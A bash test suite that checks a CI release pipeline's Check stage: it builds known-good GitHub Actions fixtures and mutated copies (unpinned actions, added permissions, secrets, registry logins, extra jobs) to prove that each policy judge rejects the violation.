#!/usr/bin/env bash
# proves: REQ-REL-017-AC12, REQ-REL-017-AC4, REQ-CHAIN-006-AC17, REQ-CHAIN-006-AC1, REQ-CHAIN-006-AC2, REQ-CHAIN-006-AC3, REQ-CHAIN-006-AC8, REQ-CHAIN-006-AC9, REQ-CHAIN-006-AC10, REQ-CHAIN-006-AC11, REQ-CHAIN-006-AC12, REQ-CHAIN-006-AC13, REQ-CHAIN-006-AC5, REQ-CHAIN-006-AC14, REQ-CHAIN-007-AC15, REQ-CHAIN-006-AC4
# The Check jobs live in release.yml (check-govulncheck and the one `check` job on ubuntu-24.04 with one witnessed step, scanners, which runs only govulncheck; sign-check signs that one record: REQ-REL-017-AC12);
# bin/check-phase.sh is the one script of the one phase.
#
# Check, static half (v0.3.0 rules 50, 53, 55, 58, 61, 63, 65, 66, 68, 70, 72, 79).
# Runs on ubuntu-24.04 or macOS with: bash, python3 + PyYAML (apt: python3-yaml), jq. No network, no secrets, no keys.
# Every judge lives in bin/chain-check-shape.py and is FIRST proven on a known-good fixture and on mutated copies (a judge that cannot fail
# is worth nothing), then applied to the real repository, which must pass. Finite grammars and allowlists, no shell analysis.
#
# WHAT IS FIXED BY AN EXISTING FILE and what is PROPOSED/UNVERIFIED (the lines marked [P] may change when the implementation PR is written):
#   [F] .github/policy/scanners.json lists the release scanners (today grype and osv-scanner); REQ-REL-004-AC1 (every scanner reports its package
#       count, zero fails); /statusz reports "fips140" (bool) and "fips140_note" (internal/server/status.go:30-31, internal/buildinfo/buildinfo.go:85-97:
#       "active (Go validated module v1.0.0, CMVP cert #5247)" for the validated build, "off" for the standard one).
#   [F] PR 1's bin/chain-verify.py contract (stage-start, verify) and PR 2's artifact names (witness-build, digests, dist, locks) and the OCI index
#       digest outputs (OUT/<variant>.tar, .digest, .manifests) of cache's assemble-image.sh.
#   [P] images arrive as files under images/ (OCI tarballs from Build's artifacts; Check logs in to no registry), the artifact names `provenance`
#       (Sign's bundle) and `check-results`/`witness-check` (Check's), the script name and command lines of bin/check-phase.sh, the guide
#       file docs/verify-release.md (the www lane's customer guide), the results file names.
#
# RULE 68 AS AMENDED BY THE OWNER (Oct 9, 16:47 EDT): Fulcio's certificate lives 10 minutes and Witness checks it at
# the TIMESTAMP's time (harness spike (d): a 13-minute command yields a record that never verifies). The audit removed
# the 540 s cap: GitHub's default job time limit bounds a hung command. The Witness flags live in ONE place, the helper
# bin/witnessed.sh (PR 2 defines it; judge `helper` below is its seam and is kept identical to PR 2's). Check is split
# into three plainly named witnessed steps (scanners / acceptance / runtime) to keep each short. The owner also asked
# for code a human can read: the stage file is four short lines, the helper is the only place with Witness flags, the
# judges accept the plain form and reject variants instead of growing clever.
#
# CREDENTIALS: Check holds NO secret, no cloud federation and NO identity token: the release scanners need none, and
# its Witness records are made with a throwaway key and signed by Sign (the sign-check job). A test below refuses a secret, a registry login and a packages/attestations permission.
#
# REQ-CHAIN-006-AC14: kind and kubectl come from the
#      runner image (no Check step for them; the k8s suite stops at its first use if one is missing), no kind action,
#      the node image by digest (`stage`, `cluster`); the runtime phase runs the k8s suite.
set -euo pipefail
# the red cases of this suite are the ones listed in test-evidence/known-red.json (KR-CHECK-1, KR-CHECK-2): the run passes only when they are EXACTLY the red cases
if [ -z "${CHAIN_KNOWN_RED_INNER:-}" ]; then
  _rc=0; _out=$(CHAIN_KNOWN_RED_INNER=1 CHAIN_FINDINGS=1 bash "$0" "$@" 2>&1) || _rc=$?
  printf '%s\n' "$_out"
  printf '%s\n' "$_out" | python3 "$(cd "$(dirname "$0")" && pwd)/chain-known-red.py" judge --suite bin/chain-check-wiring-test.sh --inner-rc "$_rc"
  exit $?
fi
root=$(cd "$(dirname "$0")/.." && pwd)
shape="$root/bin/chain-check-shape.py"
work=$(mktemp -d); trap 'rm -rf "$work"' EXIT
pass=0 failn=0
python3 -c 'import yaml' 2> /dev/null || { echo "FAIL PyYAML is required (apt: python3-yaml)"; exit 1; }
ok()  { pass=$((pass + 1)); echo "ok   $1"; }
bad() { failn=$((failn + 1)); echo "FAIL $1"; }
judge() { python3 "$shape" "$@"; }
findings_json() { # findings_json OUTPUT: the structured ids of a red case (CHAIN_FINDINGS=1; output only): the judge's "; "-joined findings, repository paths made relative
  [ "${CHAIN_FINDINGS:-}" = 1 ] || return 0
  python3 - "$root" "$1" <<'PY'
import json, sys
print("FINDINGS-JSON " + json.dumps([x for x in sys.argv[2].replace(sys.argv[1] + "/", "").split("; ") if x]))
PY
}
expect() { # expect ok|caught LABEL WORD args...  (WORD: a word the fault message must contain, for caught)
  local want=$1 label=$2 word=$3; shift 3; local out rc=0
  out=$(judge "$@" 2>&1) || rc=$?
  if [ "$want" = ok ]; then
    if [ "$rc" = 0 ]; then ok "$label"; else findings_json "$out"; bad "$label -> $out"; fi
  else
    if [ "$rc" = 1 ] && grep -Fq -- "$word" <<< "$out"; then ok "$label (caught: ${out:0:90})"; else bad "$label -> rc=$rc, wanted a refusal containing '$word': ${out:0:140}"; fi
  fi
}
mutate() { # mutate SRC DST REGEX REPLACEMENT   (a pattern that no longer matches is a FAILURE, never a skipped case)
  python3 - "$1" "$2" "$3" "$4" <<'PY' || { bad "mutation did not apply: $3"; return 1; }
import re, sys
t = open(sys.argv[1]).read()
n = re.sub(sys.argv[3], sys.argv[4].replace("\\n", "\n"), t, count=1, flags=re.S)
assert n != t, "mutation did not change the fixture"
open(sys.argv[2], "w").write(n)
PY
}
# ---- known-good fixtures ----------------------------------------------------------------------------------------------
python3 - "$work" <<'PY'
import sys, os
w = sys.argv[1]
CHK = "actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1"
UPL = "actions/upload-artifact@043fb46d1a93c77aae656e7c1c64a875d1fc6a0a # v7.0.1"
DWN = "actions/download-artifact@9000827ccba6bdab643e8b6fd33ac0654aef8333 # v8.0.2"
def dn(name, path): return f"      - uses: {DWN}\n        with:\n          name: {name}\n          path: {path}\n"
def up(name, path): return f"      - uses: {UPL}\n        with:\n          name: {name}\n          path: {path}\n"
def wit(step): return f"      - name: {step}\n        run: bash bin/witnessed-local.sh {step} bin/check-phase.sh {step}\n"
SNAP = "${{ inputs.mode != 'snapshot' }}"
stage = ("name: Release\non:\n  push:\n    tags: [\"v*.*.*\"]\npermissions: {}\njobs:\n"
         "  check-govulncheck:\n    needs: verify\n    runs-on: ubuntu-24.04\n    permissions:\n      contents: read\n    outputs:\n      artifact-id: ${{ steps.upload.outputs.artifact-id }}\n"
         f"    if: {SNAP}\n    steps:\n"
         f"      - uses: {CHK}\n        with:\n          persist-credentials: false\n"
         "      - name: install Go (pinned by checksum)\n        run: bash bin/install-scanner.sh go\n"
         "      - name: build govulncheck (pinned by go.sum)\n        run: bash bin/install-scanner.sh govulncheck\n"
         "      - name: place the built govulncheck for upload\n        run: bash bin/pack-govulncheck.sh\n"
         + f"      - id: upload\n        uses: {UPL}\n        with:\n          name: govulncheck\n          path: govulncheck-out/govulncheck\n" +
         "  check:\n    needs:\n      - check-govulncheck\n      - build-assemble\n    runs-on: ubuntu-24.04\n"
         f"    permissions:\n      contents: read\n    if: {SNAP}\n    steps:\n"
         f"      - uses: {CHK}\n        with:\n          persist-credentials: false\n"
         "      - name: install Witness (pinned by checksum)\n        run: bash bin/install-scanner.sh witness\n"
         "      - name: install Go (pinned by checksum)\n        run: bash bin/install-scanner.sh go\n"
         + f"      - uses: {DWN}\n        with:\n          artifact-ids: ${{{{ needs.check-govulncheck.outputs.artifact-id }}}}\n          path: govulncheck-dl\n" +
         "      - name: install govulncheck from its build job (its download was digest-checked)\n        run: bash bin/unpack-govulncheck.sh\n"
         + dn("digests", "witness-build") + dn("dist", "dist")
         + wit("scanners")
         + "      - name: write the record digests of this job to a file\n"
         "        run: bash bin/check-records-digests.sh ubuntu-24.04 check-records.json witness-scanners\n"
         + f"      - uses: {UPL}\n        with:\n          name: witness-check-ubuntu-24.04\n          path: witness-scanners\n"
         + up("check-results-ubuntu-24.04", "check-results") + up("check-records-ubuntu-24.04", "check-records.json"))
open(w + "/stage.yml", "w").write(stage)
GV = "python3 -I -B bin/check-govulncheck.py --scanners .github/policy/scanners.json --out check-results"
CHIP = ['case "$(uname -m)" in', "x86_64) arch=amd64 ;;", "aarch64) arch=arm64 ;;", '*) echo "unknown chip: $(uname -m)" >&2; exit 2 ;;', "esac"]
def script(chip, guard):
    cmds = ['if [ "$arch" = amd64 ]; then', GV, "fi"] if guard else [GV]
    return "#!/usr/bin/env bash\nset -euo pipefail\n" + ("\n".join(CHIP) + "\n" if chip else "") + 'case "$1" in\nscanners)\n' + "".join(c + "\n" for c in cmds) + ';;\n*) echo "unknown phase: $1" >&2; exit 2 ;;\nesac\n'
open(w + "/script.sh", "w").write(script(True, True))
open(w + "/script-plain.sh", "w").write(script(False, False))      # no chip case: the one runner is amd64 (REQ-REL-017-AC12)
open(w + "/script-chip.sh", "w").write(script(True, False))
import json
open(w + "/records.json", "w").write(json.dumps({"records": [
    {"type": "https://witness.testifysec.com/attestation-collection/v0.1", "claim": "what Build, Rebuild and Check each observed and found", "consumer": "release"},
    {"type": "https://slsa.dev/provenance/v1", "claim": "how the release was built", "consumer": "release"}]}))
open(w + "/release.yml", "w").write("""name: Release
on:
  push:
    tags: ["v*.*.*"]
jobs:
  verify:
    runs-on: ubuntu-24.04
  build-apk:
    if: ${{ inputs.mode == 'snapshot' || startsWith(github.ref, 'refs/tags/v') }}
  build-assemble:
    needs: build-apk
  sign:
    needs: [build-assemble, compare, scan, verify]
  rebuild-apk:
    needs: build-assemble
  rebuild-assemble:
    needs: rebuild-apk
  check-govulncheck:
    needs: verify
  check:
    needs: [check-govulncheck, build-assemble]
  sign-check:
    needs: [build-assemble, check, sign]
  compare:
    needs: [verify, build-assemble]
  scan:
    needs: [build-assemble, compare]
    if: ${{ inputs.mode != 'snapshot' }}
    runs-on: ubuntu-24.04
    environment: agent
    permissions:
      contents: read
      id-token: write
  release-verify:
    needs: [compare, sign, sign-check]
  release:
    needs: [verify, compare, release-verify]
""")
RUNNERS = ["ubuntu-24.04"]
def dl(name, path): return {"uses": DWN, "with": {"name": name, "path": path}}
def ul(name, path): return {"uses": UPL, "with": {"name": name, "path": path}}
sr = ["env", "-u", "ACTIONS_ID_TOKEN_REQUEST_TOKEN", "-u", "ACTIONS_ID_TOKEN_REQUEST_URL", "python3", "-I", "-B", "bin/chain-verify.py", "sign-records", "--stage", "check", "--template", ".github/policy/release-policy.template.json", "--digests", "digests.json"]
sr += [x for r in RUNNERS for x in ("--expect-digests", "rec-digests/%s/check-records.json" % r)] + ["--artifacts-dir", "artifacts", "--out", "staged"]
sr += [x for r in RUNNERS for s in ("scanners",) for x in ("--record-dir", "rec-check/%s/witness-%s" % (r, s))]
sign_check = {"needs": ["build-assemble", "check", "sign"], "runs-on": "ubuntu-24.04", "environment": "sign", "permissions": {"contents": "read", "id-token": "write"},
              "steps": [{"uses": CHK, "with": {"persist-credentials": "false"}}]
                       + [dl("witness-check-" + r, "rec-check/%s/witness-scanners" % r) for r in RUNNERS] + [dl("check-results-" + r, "artifacts/check-results-" + r) for r in RUNNERS] + [dl("check-records-" + r, "rec-digests/" + r) for r in RUNNERS]
                       + [dl(n, "witness-build") for n in ("digests", "items")] + [dl("images", "images"), dl("dist", "dist")]
                       + [dl("apk-" + r, "apks/" + r) for r in ("ubuntu-24.04", "ubuntu-24.04-arm")] + [dl("check-results-ubuntu-24.04", "check-results/ubuntu-24.04")]
                       + [{"run": "printf '%s' \"$DIGESTS\" > digests.json"}, {"run": " ".join(sr)}]
                       + [{"run": "bash bin/witness-sign-staged.sh staged/%s signed/%s" % (r, r)} for r in RUNNERS]
                       + [{"run": "bash bin/release-signatures.sh"}]
                       + [ul("signed-witness-check-" + r, "signed/" + r) for r in RUNNERS] + [ul("release-signed", "release-signed")]}
import json
open(w + "/signcheck.json", "w").write(json.dumps({"jobs": {"sign-check": sign_check}}))
os.makedirs(w + "/old/.github/workflows", exist_ok=True)
os.makedirs(w + "/old/bin", exist_ok=True)
open(w + "/old/.github/workflows/release.yml", "w").write("jobs:\n  check:\n    runs-on: ubuntu-24.04\n")
open(w + "/k8s.sh", "w").write("#!/usr/bin/env bash\nset -eo pipefail\ncreate_cluster() (\nkind create cluster --name fscache-accept --image kindest/node:v1.37.0@sha256:a1ed56cfb0e7b93589bdf97c8cd566405a265939e3620fc4f5de89adff580ae5\n)\ncreate_cluster\n")
open(w + "/acceptance.yml", "w").write("""name: Acceptance
on:
  pull_request:
jobs:
  acceptance:
    runs-on: ubuntu-latest
    steps:
      - run: echo start
      - run: bash bin/acceptance-gradle.sh
      - run: bash bin/acceptance-gradle-capped.sh
      - run: |
          for v in 1.2.0 1.2.3; do
            bash bin/acceptance-maven.sh
            bash bin/acceptance-maven-capped.sh
          done
""")
os.makedirs(w + "/plain", exist_ok=True)
for n in ("check-scan", "check-govulncheck", "check-fips", "check-artifacts", "check-acceptance", "check-guide"):
    open(f"{w}/plain/{n}" + (".py" if n == "check-govulncheck" else ".sh"), "w").write("#!/usr/bin/env bash\nset -euo pipefail\ngrype --version\nosv-scanner --version\ndocker run --rm -d image\ncurl -sS http://127.0.0.1:8080/statusz\n")
PY
# the known-good helper is the canonical text; the cases below break it one property at a time
cp "$root/bin/witnessed.sh" "$work/witnessed.sh"
expect ok "fixture: the known-good check jobs of release.yml pass the stage judge" "" stage "$work/stage.yml"
expect ok "fixture: the known-good bin/check-phase.sh passes the script judge" "" script "$work/script.sh"
printf '{"scanners": ["grype", "osv-scanner"], "source_scanners": ["govulncheck"], "pr_gate": ["grype", "inspector"]}\n' > "$work/scanners.json"
printf '{"scanners": ["osv-scanner"], "source_scanners": ["govulncheck"]}\n' > "$work/scanners1x.json"
printf '{"scanners": [], "source_scanners": ["govulncheck"]}\n' > "$work/scanners6.json"
printf '{"scanners": ["grype", "osv-scanner"], "source_scanners": ["govulncheck", "gosec"]}\n' > "$work/scanners4.json"
printf '{"scanners": ["grype", "osv-scanner"]}\n' > "$work/scanners5.json"
expect ok "fixture: the known-good Check job installs no image scanner and receives govulncheck from its build job (REQ-REL-017-AC12)" "" installs "$work/stage.yml" "$work/scanners.json"
expect ok "fixture: a scanners.json that lists only the source scanner passes too" "" installs "$work/stage.yml" "$work/scanners6.json"
expect caught "G a listed source scanner the stage does not install (gosec added to source_scanners)" "install-scanner.sh gosec" installs "$work/stage.yml" "$work/scanners4.json"
expect caught "G the build job builds govulncheck but scanners.json lists no source scanner (an unlisted build)" "install-scanner.sh govulncheck" installs "$work/stage.yml" "$work/scanners5.json"
expect ok "fixture: the known-good bin/witnessed.sh passes the helper judge (rule 68 seam)" "" helper "$work/witnessed.sh"
expect ok "fixture: the known-good chain-records.json passes the records judge" "" records "$work/records.json"
expect ok "fixture: the known-good release.yml passes the graph judge" "" graph "$work/release.yml"
expect ok "fixture: the known-good sign-check job passes the signcheck judge" "" signcheck "$work/signcheck.json"
expect ok "fixture: a tree without the per-chip and per-phase Check files passes the oldcheck judge" "" oldcheck "$work/old"
FXD_3="fixture: plain scripts that only use scanners, docker and curl pass the plain judge"
expect ok "$FXD_3" "" plain "$work"/plain/check-*.sh
expect ok "fixture: the known-good k8s suite passes the cluster judge (AC14)" "" cluster "$work/k8s.sh"
expect ok "fixture: the known-good acceptance.yml passes the suites judge (AC5)" "" suites "$work/acceptance.yml"
# ---- AC1/AC9: the stage file, mutated one rule at a time ----------------------------------------------------------------
m() { # m NAME REGEX REPL WORD LABEL
  if mutate "$work/stage.yml" "$work/$1.yml" "$2" "$3"; then expect caught "$5" "$4" stage "$work/$1.yml"; fi
}
mo() { # mo NAME REGEX REPL LABEL: a change the Check stage still accepts
  if mutate "$work/stage.yml" "$work/$1.yml" "$2" "$3"; then expect ok "$4" "" stage "$work/$1.yml"; fi
}
m s_job2 '\n  check:\n' '\n  check-arm64:\n    runs-on: ubuntu-24.04-arm\n    steps: []\n  check:\n' 'no per-chip check job' "AC1 a per-chip check-arm64 job beside check"
m s_job3 '\n  check:\n' '\n  check-amd64:\n    runs-on: ubuntu-24.04\n    steps: []\n  check:\n' 'no per-chip check job' "AC1 a per-chip check-amd64 job beside check"
m s_if '    permissions:\n      contents: read\n    if: [^\n]*\n    steps:\n      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1\n        with:\n          persist-credentials: false\n      - name: install Witness' '    permissions:\n      contents: read\n    if: always()\n    steps:\n      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1\n        with:\n          persist-credentials: false\n      - name: install Witness' 'may carry only the' "AC1 an if on the check job other than the snapshot guard"
m s_selfh '(  check:\n.*?    runs-on: )ubuntu-24.04' '\1self-hosted' 'literal' "AC12 a self-hosted runner on the Check job"
m s_matrix '(  check:\n.*?    runs-on: )ubuntu-24.04' '\1${{ matrix.runner }}' 'literal' "AC12 the Check job on a matrix expression (one literal runner, no matrix)"
m s_armrun '(  check:\n.*?    runs-on: )ubuntu-24.04' '\1ubuntu-24.04-arm' 'literal' "AC12 the Check job on the arm64 chip (the one runner is amd64)"
m s_latest '(  check:\n.*?    runs-on: )ubuntu-24.04' '\1ubuntu-latest' 'literal' "AC12 the Check job on another label than the literal ubuntu-24.04"
m s_strategy '(  check:\n    needs:\n      - check-govulncheck\n      - build-assemble\n    runs-on: ubuntu-24.04\n)' '\1    strategy:\n      matrix:\n        runner:\n          - ubuntu-24.04\n          - ubuntu-24.04-arm\n' 'job keys' "AC12 a matrix over both chips put back (no strategy at all)"
m s_ffalse '(  check:\n    needs:\n      - check-govulncheck\n      - build-assemble\n    runs-on: ubuntu-24.04\n)' '\1    strategy:\n      fail-fast: false\n' 'job keys' "AC12 a strategy key on the Check job"
m s_out '    permissions:\n      contents: read\n    if: [^\n]*\n    steps:\n      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1\n        with:\n          persist-credentials: false\n      - name: install Witness' '    permissions:\n      contents: read\n    outputs:\n      records: x\n    steps:\n      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1\n        with:\n          persist-credentials: false\n      - name: install Witness' 'job keys' "REL-011-AC1 a job output on the check job (the records travel as an artifact per chip)"
m s_envsign '(  check:\n)' '\1    environment: sign\n' 'job keys' "AC1 the check job in the environment sign (only the four sign jobs are)"
m s_cont '(  check:\n    needs:\n      - check-govulncheck\n      - build-assemble\n    runs-on: ubuntu-24.04\n)' '\1    container: alpine\n' 'job keys' "AC1 a job container"
m s_serv '(  check:\n    needs:\n      - check-govulncheck\n      - build-assemble\n    runs-on: ubuntu-24.04\n)' '\1    services: {db: {image: x}}\n' 'job keys' "AC1 job services"
m s_env '(  check:\n    needs:\n      - check-govulncheck\n      - build-assemble\n    runs-on: ubuntu-24.04\n)' '\1    env: {X: y}\n' 'job keys' "AC1 job env"
m s_def '(  check:\n    needs:\n      - check-govulncheck\n      - build-assemble\n    runs-on: ubuntu-24.04\n)' '\1    defaults: {run: {shell: sh}}\n' 'job keys' "AC1 job defaults"
m s_needs '    needs:\n      - check-govulncheck\n      - build-assemble\n' '    needs: x\n' 'must need exactly' "AC1 a needs on another job"
m s_nobuild '      - check-govulncheck\n      - build-assemble\n' '      - check-govulncheck\n' 'must need exactly' "AC1 check does not wait for build-assemble"
m s_xrb '      - build-assemble\n    runs-on' '      - build-assemble\n      - rebuild-assemble\n    runs-on' 'must need exactly' "AC1 check waits for rebuild-assemble too"
m s_pkgw '(  check:\n    needs:\n      - check-govulncheck\n      - build-assemble\n    runs-on: ubuntu-24.04\n    permissions:\n      contents: read\n)' '\1      packages: write\n' 'permissions' "AC1 packages: write"
m s_pkgr '(  check:\n    needs:\n      - check-govulncheck\n      - build-assemble\n    runs-on: ubuntu-24.04\n    permissions:\n      contents: read\n)' '\1      packages: read\n' 'permissions' "AC1 packages: read (images travel as files)"
m s_att '(  check:\n    needs:\n      - check-govulncheck\n      - build-assemble\n    runs-on: ubuntu-24.04\n    permissions:\n      contents: read\n)' '\1      attestations: write\n' 'permissions' "AC1 attestations: write"
m s_idw '(  check:\n    needs:\n      - check-govulncheck\n      - build-assemble\n    runs-on: ubuntu-24.04\n    permissions:\n      contents: read\n)' '\1      id-token: write\n' 'permissions' "REL-011-AC1 id-token: write put back on the Check job"
m s_idn '(  check:\n    needs:\n      - check-govulncheck\n      - build-assemble\n    runs-on: ubuntu-24.04\n    permissions:\n      contents: read\n)' '\1      id-token: none\n' 'permissions' "REL-011-AC1 an id-token key (even none) on the Check job"
m s_sec 'name: scanners' 'name: scanners\n        env:\n          K: ${{ secrets.SNYK_TOKEN }}' 'step keys' "AC1 a secret in a step"
m s_login '      - name: install Witness' '      - name: login\n        run: echo x | docker login ghcr.io -u u --password-stdin\n      - name: install Witness' 'registry login' "AC1 a registry login"
m s_unp '(  check:\n.*?uses: actions/checkout@)3d3c42e5aac5ba805825da76410c181273ba90b1' '\1v4' 'digest-pinned' "AC1 an unpinned checkout in the Check job"
m s_persist '(  check:\n.*?persist-credentials: )false' '\1true' 'persist-credentials' "AC1 persisted credentials in the Check job"
m s_prov 'name: dist\n          path: dist\n' 'name: provenance\n          path: provenance\n      - uses: actions/download-artifact@9000827ccba6bdab643e8b6fd33ac0654aef8333 # v8.0.2\n        with:\n          name: dist\n          path: dist\n' 'download-artifact' "rule 58 the Check job downloads Sign's provenance"
m s_dlname 'name: dist\n          path: dist' 'name: not-listed\n          path: dist' 'download-artifact' "AC1 a download outside the allowlist"
m s_dlbin 'path: dist' 'path: bin' 'download-artifact' "AC1 a download into bin/"
m s_upname 'name: check-results' 'name: anything' 'upload-artifact' "AC1 an upload outside the allowlist"
m s_ghscr '      - name: install Witness' '      - uses: actions/github-script@60a0d83039c74a4aee543508d2ffcb1c3799cdea # v7.0.1\n      - name: install Witness' 'uses not allowed' "AC1 github-script"
m s_comp '      - name: install Witness' '      - uses: ./.github/actions/x\n      - name: install Witness' 'uses not allowed' "AC1 a local composite action"
m s_after '      - uses: actions/upload-artifact@043fb46d1a93c77aae656e7c1c64a875d1fc6a0a # v7.0.1\n        with:\n          name: witness-check' '      - uses: actions/download-artifact@9000827ccba6bdab643e8b6fd33ac0654aef8333 # v8.0.2\n        with:\n          name: dist\n          path: dist2\n      - uses: actions/upload-artifact@043fb46d1a93c77aae656e7c1c64a875d1fc6a0a # v7.0.1\n        with:\n          name: witness-check' 'after Witness' "AC1 a download after Witness started"
m s_direct 'run: bash bin/witnessed-local.sh scanners bin/check-phase.sh scanners' 'run: witness run --step scanners -- ./bin/check-stage.sh' 'witnessed-local.sh' "AC11 a direct witness run in the stage file (the helper is the one place)"
m s_tmo 'run: bash bin/witnessed-local.sh scanners bin/check-phase.sh scanners' 'run: timeout 540 bash bin/witnessed-local.sh scanners bin/check-phase.sh scanners' 'witnessed-local.sh' "AC11 timeout boilerplate repeated in the stage file"
m s_name 'witnessed-local.sh scanners bin/check-phase.sh scanners' 'witnessed-local.sh checks bin/check-phase.sh checks' 'exactly' "AC11 a step name outside the closed list"
m s_mism 'witnessed-local.sh scanners bin/check-phase.sh scanners' 'witnessed-local.sh scanners bin/check-phase.sh runtime' 'witnessed-local.sh' "AC11 the step name and the phase differ"
m s_four '      - uses: actions/upload-artifact@043fb46d1a93c77aae656e7c1c64a875d1fc6a0a # v7.0.1\n        with:\n          name: witness-check' '      - name: extra\n        run: bash bin/witnessed-local.sh extra bin/check-phase.sh extra\n      - uses: actions/upload-artifact@043fb46d1a93c77aae656e7c1c64a875d1fc6a0a # v7.0.1\n        with:\n          name: witness-check' 'STEP one of' "AC12 a second witnessed step"
m s_acc '      - uses: actions/upload-artifact@043fb46d1a93c77aae656e7c1c64a875d1fc6a0a # v7.0.1\n        with:\n          name: witness-check' '      - name: acceptance\n        run: bash bin/witnessed-local.sh acceptance bin/check-phase.sh acceptance\n      - uses: actions/upload-artifact@043fb46d1a93c77aae656e7c1c64a875d1fc6a0a # v7.0.1\n        with:\n          name: witness-check' 'STEP one of' "AC12 the acceptance witnessed step (no acceptance check runs in the release)"
m s_rt '      - uses: actions/upload-artifact@043fb46d1a93c77aae656e7c1c64a875d1fc6a0a # v7.0.1\n        with:\n          name: witness-check' '      - name: runtime\n        run: bash bin/witnessed-local.sh runtime bin/check-phase.sh runtime\n      - uses: actions/upload-artifact@043fb46d1a93c77aae656e7c1c64a875d1fc6a0a # v7.0.1\n        with:\n          name: witness-check' 'STEP one of' "AC12 the runtime witnessed step (no runtime, FIPS, artifact or guide check runs in the release)"
m s_threeup '          path: witness-scanners\n' '          path: elsewhere\n' 'upload-artifact' "AC12 a record directory is not what witness-check uploads"
m s_img2 'name: dist\n          path: dist\n' 'name: dist\n          path: dist\n      - uses: actions/download-artifact@9000827ccba6bdab643e8b6fd33ac0654aef8333 # v8.0.2\n        with:\n          name: images\n          path: images\n' 'downloads the images' "AC12 the images artifact downloaded (no image is scanned in the release)"
m s_xgr '(install-scanner.sh witness\n)' '\1      - name: install grype (pinned by checksum)\n        run: bash bin/install-scanner.sh grype\n' 'image scanner grype' "AC12 the grype install put back (check-scan.sh does not run in the release)"
m s_xosv '(install-scanner.sh witness\n)' '\1      - name: install osv-scanner (pinned by checksum)\n        run: bash bin/install-scanner.sh osv-scanner\n' 'image scanner osv-scanner' "AC12 the osv-scanner install put back"
m s_xnogo '(install-scanner.sh witness\n)      - name: install Go \(pinned by checksum\)\n        run: bash bin/install-scanner.sh go\n' '\1' 'exactly its' "G Check without the pinned Go install (the scan runs with it)"
m s_xnogv '      - name: install govulncheck from its build job[^\n]*\n        run: bash bin/unpack-govulncheck.sh\n' '' 'exactly its' "G Check without the govulncheck install"
m s_xgvord '(      - name: install Go \(pinned by checksum\)\n        run: bash bin/install-scanner.sh go\n)(      - uses: [^\n]*\n        with:\n          artifact-ids: \$\{\{ needs.check-govulncheck.outputs.artifact-id \}\}\n          path: govulncheck-dl\n)' '\2\1' 'exactly' "G the pinned Go installed after the govulncheck download"
m s_xgvdir 'run: bash bin/unpack-govulncheck.sh' 'run: bash bin/unpack-govulncheck.sh /tmp' 'exactly' "G govulncheck installed into another directory"
m s_xgvgo '(install-scanner.sh witness\n)      - name: install Go \(pinned by checksum\)\n        run: bash bin/install-scanner.sh go\n' '\1      - uses: actions/setup-go@b7ad1dad31e06c5925ef5d2fc7ad053ef454303e # v7.0.0\n        with:\n          go-version-file: go.mod\n' 'uses not allowed' "G the setup-go action in place of the pinned Go install in Check (its bytes are not pinned by a repository checksum)"
m g_cred '(  check-govulncheck:\n    needs: verify\n    runs-on: ubuntu-24.04\n    permissions:\n      contents: read\n)' '\1      id-token: write\n' 'permissions' "REL-011-AC1 govulncheck-build granted id-token: write (a build in a job with a credential)"
m g_gvold '(  check-govulncheck:\n.*?    if: )[^\n]*' "\\1\${{ inputs.mode != 'snapshot' && ((github.event_name == 'push' && (startsWith(github.ref, 'refs/tags/v') || startsWith(github.ref, 'refs/heads/release/'))) || inputs.dry-run == true) }}" 'may carry only the `if`' "REQ-REL-017 check-govulncheck with the old ref guard and the dry-run alternative (release.yml has no branch push and no dry run)"
m g_gvother '(  check-govulncheck:\n.*?    if: )[^\n]*' "\\1\${{ always() }}" 'may carry only the `if`' "REL-011-AC1 check-govulncheck with another if"
mo g_gvnoif '(  check-govulncheck:\n.*?)    if: [^\n]*\n' '\1' "REQ-REL-017 check-govulncheck with no if is the Check stage (it needs verify, so it is skipped with it)"
m g_gvnoverify '(  check-govulncheck:\n)    needs: verify\n' '\1' 'must need exactly verify' "REQ-REL-017-AC4 check-govulncheck without needs verify"
m g_gvneedsb '(  check-govulncheck:\n    needs: )verify' '\1build-assemble' 'must need exactly verify' "REQ-REL-017-AC4 check-govulncheck needs another job than verify"
m g_gvnodry '(  check-govulncheck:\n.*?    if: )[^\n]*' "\\1\${{ inputs.mode != 'snapshot' && github.event_name == 'push' && (startsWith(github.ref, 'refs/tags/v') || startsWith(github.ref, 'refs/heads/release/')) }}" 'may carry only the `if`' "REL-011-AC1 check-govulncheck without the dry-run alternative"
m g_envjob '  check-govulncheck:\n' '  check-govulncheck:\n    environment: agent\n' 'may hold exactly' "REL-011-AC1 govulncheck-build gets an environment"
m g_pkgs '(  check-govulncheck:\n    needs: verify\n    runs-on: ubuntu-24.04\n    permissions:\n      contents: read\n)' '\1      packages: write\n' 'permissions' "REL-011-AC1 govulncheck-build granted packages: write"
m c_noneed '    needs:\n      - check-govulncheck\n' '    needs:\n' 'must need exactly' "REL-011-AC1 the Check job does not need check-govulncheck"
m c_buildc '(  check:\n    needs:\n      - check-govulncheck\n      - build-assemble\n    runs-on: ubuntu-24.04\n    permissions:\n      contents: read\n    if: [^\n]*\n    steps:\n)' '\1      - name: m\n        run: bash bin/install-scanner.sh govulncheck\n' 'witnessed-local.sh' "REL-011-AC1 the hidden govulncheck build put back in the Check job"
m c_dlonly '(      - uses: [^\n]*\n        with:\n          artifact-ids: [^\n]*\n          path: )govulncheck-dl\n' '\1bin\n' 'download-artifact' "REL-011-AC1 the govulncheck artifact downloaded into bin/"
m g_sec '(      - name: build govulncheck \(pinned by go.sum\)\n)' '\1        env:\n          K: ${{ secrets.X }}\n' 'secret' "REL-011-AC1 govulncheck-build reads a secret"
m g_noout '    outputs:\n      artifact-id: [^\n]*\n' '' 'artifact-id' "REL-011-AC1 govulncheck-build exposes no artifact-id output"
m g_outw '(      artifact-id: \$\{\{ steps.upload.outputs.)artifact-id' '\1artifact-digest' 'artifact-id' "REL-011-AC1 govulncheck-build's output is not the upload's artifact-id"
m g_noid '      - id: upload\n        uses:' '      - uses:' 'id: upload' "REL-011-AC1 the upload step has no id (the output would be empty)"
